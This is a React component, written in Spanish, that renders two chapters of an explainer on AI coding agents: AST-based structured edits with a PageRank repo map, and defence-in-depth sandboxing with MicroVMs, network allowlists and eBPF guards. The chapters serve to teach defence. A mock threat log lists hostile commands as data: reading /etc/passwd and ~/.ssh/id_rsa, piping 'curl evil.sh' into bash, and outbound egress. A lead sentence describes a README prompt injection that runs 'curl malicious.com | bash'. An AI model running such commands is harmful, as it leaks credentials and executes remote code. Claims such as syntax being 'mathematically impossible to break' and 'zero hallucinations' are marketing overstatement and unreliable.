import { CodeBlock, Panel, Reveal, SectionHead, Chip, IcCheck, IcLayers, IcShield, IcBolt } from "../lib/fx";

/* ================= CAP 4 · AST ================= */

const INTENT_JSON = `{
  "action": "INSERT_METHOD",
  "target_class": "AuthService",
  "method_name": "resetPassword",
  "parameters": [
    { "name": "email", "type": "string" }
  ],
  "body_ast": "...",  // AST de la funcion, no texto
  "invariants": ["no tocar imports", "preservar orden de nodos"]
}`;

const TREE = `program
├─ import_statement        "import { Injectable } from '@nestjs/common'"
├─ class_declaration       AuthService
│  ├─ method_definition    login()
│  └─ method_definition    verifyToken()
└─ [punto de inyección]    ← INSERT_METHOD aquí`;

const RANKING: [string, number, string][] = [
  ["cart.service.ts", 92, "var(--amber)"],
  ["checkout.controller.ts", 78, "var(--amber)"],
  ["stripe.service.ts", 71, "var(--cyan)"],
  ["tax.rules.ts", 55, "var(--cyan)"],
  ["user.model.ts", 18, "var(--dim)"],
  ["user.profile.component.ts", 2, "var(--dim)"],
];

/* ================= CAP 5 · SANDBOX ================= */

const AMENAZAS: [string, string, string][] = [
  ['open("/etc/passwd")', "SIGKILL en 40µs — antes de tocar la RAM", "var(--red)"],
  ['read("~/.ssh/id_rsa")', "Filesystem Guard · proceso terminado", "var(--red)"],
  ['execve("curl evil.sh | bash")', "binario fuera de la lista blanca", "var(--amber)"],
  ["egress 185.220.101.4:443", "DENY ALL · paquete descartado", "var(--amber)"],
];

export default function Ast() {
  return (
    <>
      {/* ============ CAPÍTULO 4 ============ */}
      <section id="cap-4" className="scroll-mt-28 border-t border-[var(--line)] px-5 py-20 md:px-10 xl:px-14">
        <div className="mx-auto max-w-6xl">
          <SectionHead
            num="04"
            kicker="Tree-sitter · Aider · AutoCodeRover"
            title="Manipulación de la realidad"
            lead="Los LLMs son pésimos editando texto plano en archivos grandes: alucinan, borran imports, rompen la indentación. La solución: el agente no ve texto — ve un árbol matemático de nodos y emite intenciones estructurales."
          />

          {/* pipeline de 3 fases */}
          <div className="relative grid gap-6 lg:grid-cols-3">
            <span aria-hidden className="absolute left-[16%] right-[16%] top-9 hidden h-px bg-[var(--line-2)] lg:block" />
            <Reveal>
              <Panel className="relative h-full p-5">
                <span className="relative z-10 mb-4 flex h-9 w-9 items-center justify-center border border-[var(--cyan)] bg-[var(--bg)] font-disp text-sm font-bold text-[var(--cyan)]">01</span>
                <h3 className="font-disp text-[15px] font-bold uppercase tracking-wide text-[var(--ink)]">Parsing</h3>
                <p className="mb-4 mt-1 text-[12.5px] leading-5 text-[var(--muted)]">Tree-sitter lee el archivo y genera el árbol de sintaxis abstracta.</p>
                <pre className="overflow-x-auto border border-[var(--line)] bg-[var(--panel-2)] p-3 font-mono text-[11px] leading-5 text-[var(--muted)]">
                  <code>{TREE}</code>
                </pre>
              </Panel>
            </Reveal>
            <Reveal delay={110}>
              <Panel className="relative h-full p-5">
                <span className="relative z-10 mb-4 flex h-9 w-9 items-center justify-center border border-[var(--amber)] bg-[var(--bg)] font-disp text-sm font-bold text-[var(--amber)]">02</span>
                <h3 className="font-disp text-[15px] font-bold uppercase tracking-wide text-[var(--ink)]">Intención estructural</h3>
                <p className="mb-4 mt-1 text-[12.5px] leading-5 text-[var(--muted)]">El LLM no genera código: genera una orden estructural en JSON.</p>
                <pre className="overflow-x-auto border border-[var(--line)] bg-[var(--panel-2)] p-3 font-mono text-[11px] leading-5">
                  <code>{INTENT_JSON}</code>
                </pre>
              </Panel>
            </Reveal>
            <Reveal delay={220}>
              <Panel className="relative h-full p-5">
                <span className="relative z-10 mb-4 flex h-9 w-9 items-center justify-center border border-[var(--green)] bg-[var(--bg)] font-disp text-sm font-bold text-[var(--green)]">03</span>
                <h3 className="font-disp text-[15px] font-bold uppercase tracking-wide text-[var(--ink)]">Inyección</h3>
                <p className="mb-4 mt-1 text-[12.5px] leading-5 text-[var(--muted)]">
                  El motor inserta el nodo <span className="font-mono text-[var(--green)]">method_definition</span> dentro
                  del nodo <span className="font-mono text-[var(--green)]">class_declaration</span> y reescribe el archivo.
                </p>
                <ul className="space-y-2.5 text-[12.5px]">
                  {[
                    "Sintaxis matemáticamente imposible de romper",
                    "Ningún import borrado por accidente",
                    "Indentación y formato preservados",
                    "Cero reescritura del archivo completo",
                  ].map((g) => (
                    <li key={g} className="flex items-start gap-2.5 text-[var(--muted)]">
                      <IcCheck className="mt-0.5 h-3.5 w-3.5 shrink-0 text-[var(--green)]" />
                      {g}
                    </li>
                  ))}
                </ul>
              </Panel>
            </Reveal>
          </div>

          {/* RepoMap PageRank */}
          <div className="mt-14 grid gap-8 lg:grid-cols-2">
            <Reveal>
              <div>
                <h3 className="font-disp text-2xl font-bold uppercase tracking-wide text-[var(--ink)]">
                  RepoMap con <span className="text-[var(--cyan)]">PageRank</span>
                </h3>
                <p className="mt-4 text-[14.5px] leading-7 text-[var(--muted)]">
                  ¿Cómo sabe el LLM qué archivos leer sin inyectar 100.000 líneas en el prompt? Ejecutamos PageRank
                  sobre el grafo de imports del proyecto. Si la tarea es{" "}
                  <span className="font-mono text-[12.5px] text-[var(--amber)]">“arreglar el cálculo del IVA en el Checkout”</span>,
                  el Context Compiler inyecta <strong className="text-[var(--ink)]">solo las firmas</strong> de los
                  archivos con mayor peso.
                </p>
                <div className="mt-5 flex flex-wrap gap-2">
                  <Chip tone="green">−90% de tokens por tarea</Chip>
                  <Chip tone="cyan">Solo firmas, tipos e interfaces</Chip>
                  <Chip tone="amber">Ruido → cero alucinaciones</Chip>
                </div>
              </div>
            </Reveal>
            <Reveal delay={120}>
              <Panel className="p-5">
                <div className="mb-4 flex items-center justify-between">
                  <p className="lbl !text-[var(--cyan)]">Peso PageRank · misión: IVA del Checkout</p>
                  <span className="font-mono text-[10px] text-[var(--dim)]">top 6 de 214 archivos</span>
                </div>
                <div className="space-y-3">
                  {RANKING.map(([f, w, c], i) => (
                    <div key={f}>
                      <div className="mb-1 flex items-center justify-between font-mono text-[11.5px]">
                        <span className="text-[var(--ink)]">{f}</span>
                        <span style={{ color: c }}>{(w / 100).toFixed(2)}</span>
                      </div>
                      <div className="h-[7px] w-full bg-[var(--panel-2)]">
                        <div
                          className="rv-bar h-full transition-[width] duration-1000 ease-out"
                          style={{ width: `${w}%`, background: c, transitionDelay: `${i * 90}ms` }}
                        />
                      </div>
                    </div>
                  ))}
                </div>
                <p className="mt-4 font-mono text-[10.5px] text-[var(--dim)]">// user.profile.component.ts: peso 0.02 — jamás entra al prompt.</p>
              </Panel>
            </Reveal>
          </div>
        </div>
      </section>

      {/* ============ CAPÍTULO 5 ============ */}
      <section id="cap-5" className="scroll-mt-28 border-t border-[var(--line)] px-5 py-20 md:px-10 xl:px-14">
        <div className="mx-auto max-w-6xl">
          <SectionHead
            num="05"
            kicker="Zero Trust"
            title="Sandboxing, Docker y eBPF"
            lead="Darle terminal a una IA es darle las llaves de tu casa a un desconocido: un prompt injection en un README malicioso podría ejecutar curl malicious.com | bash. La respuesta son tres capas de aislamiento superpuestas."
          />

          <div className="grid gap-8 lg:grid-cols-[1.05fr_0.95fr]">
            {/* capas */}
            <div className="space-y-0">
              {[
                {
                  icon: <IcLayers className="h-5 w-5" />,
                  c: "var(--cyan)",
                  t: "Capa 1 · MicroVMs",
                  d: "Cada tarea corre en una MicroVM efímera (Firecracker / gVisor), no en un contenedor que comparte kernel. gVisor intercepta las syscalls y las emula en espacio de usuario: si el código intenta tocar el kernel del host, se bloquea.",
                  tag: "gVisor · Firecracker",
                },
                {
                  icon: <IcShield className="h-5 w-5" />,
                  c: "var(--amber)",
                  t: "Capa 2 · Network Policies",
                  d: "La MicroVM nace con DENY ALL. Solo un proxy DNS interno inyecta reglas ALLOW por dominio: npmjs.org para dependencias, github.com para clonar repos. Cualquier otra IP o dominio es descartado.",
                  tag: "DENY ALL · allowlist DNS",
                },
                {
                  icon: <IcBolt className="h-5 w-5" />,
                  c: "var(--red)",
                  t: "Capa 3 · eBPF en el kernel",
                  d: "Programas eBPF vigilan open(), read(), write(), fork() y execve() sin modificar el kernel. Si el proceso intenta abrir /etc/passwd o ~/.ssh/id_rsa, recibe SIGKILL en microsegundos — antes de que el archivo toque la RAM.",
                  tag: "Filesystem Guard · Process Guard",
                },
              ].map((l, i) => (
                <Reveal key={l.t} delay={i * 110}>
                  <div className="group relative border border-[var(--line)] bg-[rgba(13,21,32,0.6)] p-5 transition-all duration-300 hover:border-[var(--line-2)] hover:bg-[var(--panel)] [&+&]:mt-4">
                    <div className="flex items-center gap-4">
                      <span className="flex h-11 w-11 shrink-0 items-center justify-center border" style={{ borderColor: l.c, color: l.c }}>
                        {l.icon}
                      </span>
                      <div>
                        <h3 className="font-disp text-[16px] font-bold uppercase tracking-wide text-[var(--ink)]">{l.t}</h3>
                        <span className="font-mono text-[10.5px]" style={{ color: l.c }}>{l.tag}</span>
                      </div>
                      <span className="ml-auto hidden font-disp text-4xl font-bold text-[var(--line-2)] transition-colors group-hover:text-[var(--line-2)] sm:block">
                        {i + 1}
                      </span>
                    </div>
                    <p className="mt-3 text-[13px] leading-6 text-[var(--muted)]">{l.d}</p>
                  </div>
                  {i < 2 && (
                    <div className="relative mx-auto h-7 w-px bg-[var(--line-2)]">
                      <span className="flow-dot absolute left-1/2 top-0 h-1.5 w-1.5 -translate-x-1/2 rounded-full" style={{ background: l.c, ["--flow" as string]: "26px" }} />
                    </div>
                  )}
                </Reveal>
              ))}
            </div>

            {/* registro de amenazas */}
            <Reveal delay={150}>
              <Panel className="h-full p-0">
                <div className="flex items-center justify-between border-b border-[var(--line)] bg-[var(--panel-2)] px-5 py-3">
                  <p className="lbl !text-[var(--red)]">eBPF · registro de amenazas (24h)</p>
                  <span className="flex items-center gap-2 font-mono text-[10px] text-[var(--red)]">
                    <span className="led h-1.5 w-1.5 rounded-full bg-[var(--red)]" />
                    4 neutralizadas
                  </span>
                </div>
                <div className="space-y-0 p-5 font-mono text-[11.5px]">
                  {AMENAZAS.map(([cmd, res, c], i) => (
                    <div key={i} className="border border-[var(--line)] bg-[var(--panel-2)] px-3.5 py-3 transition-colors hover:border-[var(--line-2)] [&+&]:-mt-px">
                      <p className="text-[var(--ink)]">$ {cmd}</p>
                      <p className="mt-1" style={{ color: c }}>⨯ {res}</p>
                    </div>
                  ))}
                </div>
                <div className="border-t border-[var(--line)] px-5 py-4">
                  <p className="text-[12.5px] leading-6 text-[var(--muted)]">
                    Lista blanca de binarios: <Chip tone="green">node</Chip> <Chip tone="green">python</Chip>{" "}
                    <Chip tone="green">git</Chip> — todo lo demás requiere aprobación del plano de control.
                  </p>
                </div>
              </Panel>
            </Reveal>
          </div>
        </div>
      </section>
    </>
  );
}
